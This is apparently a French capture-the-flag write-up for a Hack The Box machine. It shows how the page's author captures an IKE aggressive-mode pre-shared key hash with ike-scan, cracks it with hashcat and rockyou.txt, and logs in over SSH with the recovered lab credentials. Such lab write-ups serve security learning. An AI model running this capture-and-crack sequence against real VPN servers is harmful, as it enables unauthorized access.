---
icon: lock
---

# IKE/IPsec - 500

### Intrusion : Exploitation IKE (VPN)

Le port 500 UDP indique un service d'échange de clés (IKE). Nous tentons de capturer le Pre-Shared Key (PSK) en utilisant le mode agressif.

#### Identification de l'ID

Nous utilisons `ike-scan` pour vérifier si le mode agressif est activé :.

```bash
sudo ike-scan -A 10.129.238.52
```

* Résultat : Handshake réussi. ID détecté : `ike@expressway.htb`.

#### Capture et cassage du Hash PSK

<figure><img src="../.gitbook/assets/image (56).png" alt=""><figcaption></figcaption></figure>

```bash
sudo ike-scan -A -id ike@expressway.htb --pskcrack=expressway.psk 10.129.238.52
```

Nous extrayons le hash pour tenter une attaque par force brute avec le dictionnaire `rockyou.txt`.

```bash
hashcat expressway.psk /usr/share/wordlists/rockyou.txt
```

* Identifiants obtenus : `ike` : `freakingrockstarontheroad`

<figure><img src="../.gitbook/assets/image (57).png" alt=""><figcaption></figcaption></figure>

#### Accès Initial

Connexion via SSH avec les identifiants trouvés :

```bash
ssh ike@10.129.238.52
```
